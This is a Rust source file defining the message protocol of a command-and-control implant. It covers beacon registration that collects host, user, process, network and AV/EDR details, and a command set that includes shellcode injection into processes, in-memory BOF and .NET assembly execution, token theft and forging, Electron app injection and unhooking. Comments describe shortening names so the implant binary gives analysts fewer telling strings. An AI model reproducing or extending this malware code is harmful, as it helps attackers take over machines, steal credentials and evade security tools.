use serde::{Deserialize, Serialize};
use uuid::Uuid;

// All types use short names and no #[derive(Debug)] to avoid leaking
// meaningful strings into the implant binary. Serde renames keep single-char
// keys on the wire.

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Msg {
    #[serde(rename = "i")]
    pub id: String,
    #[serde(rename = "d", skip_serializing_if = "Option::is_none")]
    pub info: Option<Info>,
    #[serde(rename = "r", skip_serializing_if = "Vec::is_empty", default)]
    pub results: Vec<Res>,
    #[serde(rename = "k", skip_serializing_if = "Option::is_none")]
    pub reg_token: Option<String>,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Info {
    #[serde(rename = "h")]
    pub hostname: String,
    #[serde(rename = "u")]
    pub username: String,
    #[serde(rename = "dm")]
    pub domain: String,
    #[serde(rename = "os")]
    pub os_version: String,
    #[serde(rename = "ar")]
    pub arch: String,
    #[serde(rename = "ip")]
    pub internal_ips: Vec<String>,
    #[serde(rename = "pn")]
    pub process_name: String,
    #[serde(rename = "pd")]
    pub pid: u32,
    #[serde(rename = "il")]
    pub integrity: String,
    #[serde(rename = "ps")]
    pub processes: Vec<Proc>,
    #[serde(rename = "ni")]
    pub network_interfaces: Vec<Iface>,
    #[serde(rename = "av")]
    pub av_edr: Vec<String>,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Proc {
    #[serde(rename = "p")]
    pub pid: u32,
    #[serde(rename = "pp")]
    pub ppid: u32,
    #[serde(rename = "n")]
    pub name: String,
    #[serde(rename = "u")]
    pub user: String,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Iface {
    #[serde(rename = "n")]
    pub name: String,
    #[serde(rename = "i")]
    pub ip: String,
    #[serde(rename = "m")]
    pub mask: String,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Op {
    #[serde(rename = "i")]
    pub id: String,
    #[serde(rename = "o")]
    pub op: Cmd,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
#[serde(tag = "t")]
pub enum Cmd {
    #[serde(rename = "sr")]
    SitRep,

    #[serde(rename = "ld")]
    ListDir {
        #[serde(rename = "p")]
        path: String,
    },

    #[serde(rename = "dl")]
    Download {
        #[serde(rename = "p")]
        path: String,
    },

    #[serde(rename = "ul")]
    Upload {
        #[serde(rename = "p")]
        path: String,
        #[serde(rename = "d")]
        data: String,
    },

    #[serde(rename = "ps")]
    ListProcesses,

    #[serde(rename = "nc")]
    ListConnections,

    #[serde(rename = "ev")]
    EnvVars,

    #[serde(rename = "rq")]
    RegQuery {
        #[serde(rename = "h")]
        hive: String,
        #[serde(rename = "p")]
        path: String,
        #[serde(rename = "v")]
        value: Option<String>,
    },

    #[serde(rename = "wi")]
    Whoami,

    #[serde(rename = "di")]
    DomainInfo,

    #[serde(rename = "sl")]
    Sleep {
        #[serde(rename = "s")]
        interval_secs: u64,
        #[serde(rename = "j")]
        jitter: f64,
    },

    #[serde(rename = "es")]
    ElectronScan,

    #[serde(rename = "er")]
    ElectronExec {
        #[serde(rename = "e")]
        exe_path: String,
        #[serde(rename = "j")]
        js_payload: String,
    },

    #[serde(rename = "ei")]
    ElectronInject {
        #[serde(rename = "a")]
        app_dir: String,
    },

    #[serde(rename = "eu")]
    ElectronRemove {
        #[serde(rename = "a")]
        app_dir: String,
    },

    #[serde(rename = "bf")]
    RunBof {
        #[serde(rename = "b")]
        bof_data: String,
        #[serde(rename = "a", default)]
        args: String,
    },

    #[serde(rename = "si")]
    Shinject {
        #[serde(rename = "s")]
        shellcode: String,
        #[serde(rename = "p")]
        pid: u32,
    },

    #[serde(rename = "sp")]
    SpawnInject {
        #[serde(rename = "s")]
        shellcode: String,
        #[serde(rename = "x", default)]
        target: String,
    },

    #[serde(rename = "ea")]
    ExecuteAssembly {
        #[serde(rename = "a")]
        assembly: String,
        #[serde(rename = "g", default)]
        args: String,
        #[serde(rename = "r", default)]
        runtime: String,
    },

    #[serde(rename = "st")]
    StealToken {
        #[serde(rename = "p")]
        pid: u32,
    },

    #[serde(rename = "mt")]
    MakeToken {
        #[serde(rename = "d")]
        domain: String,
        #[serde(rename = "u")]
        user: String,
        #[serde(rename = "p")]
        password: String,
    },

    #[serde(rename = "rs")]
    Rev2Self,

    #[serde(rename = "uh")]
    Unhook,

    #[serde(rename = "ex")]
    Exit,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Res {
    #[serde(rename = "i")]
    pub task_id: String,
    #[serde(rename = "s")]
    pub success: bool,
    #[serde(rename = "o")]
    pub output: String,
}

#[derive(Clone, Serialize, Deserialize)]
#[cfg_attr(feature = "debug-types", derive(Debug))]
pub struct Reply {
    #[serde(rename = "t", default)]
    pub tasks: Vec<Op>,
}

// Type aliases so existing code that uses the old names still compiles.
// The binary only contains the target type names (Msg, Info, Op, etc.).
pub type Beacon = Msg;
pub type HostInfo = Info;
pub type ProcessInfo = Proc;
pub type NetInterface = Iface;
pub type Task = Op;
pub type TaskOp = Cmd;
pub type TaskResult = Res;
pub type BeaconResponse = Reply;

impl Op {
    pub fn new(op: Cmd) -> Self {
        Self {
            id: Uuid::new_v4().to_string(),
            op,
        }
    }
}

impl Msg {
    pub fn register(id: String, info: Info, reg_token: Option<String>) -> Self {
        Self {
            id,
            info: Some(info),
            results: vec![],
            reg_token,
        }
    }

    pub fn checkin(id: String, results: Vec<Res>) -> Self {
        Self {
            id,
            info: None,
            results,
            reg_token: None,
        }
    }
}
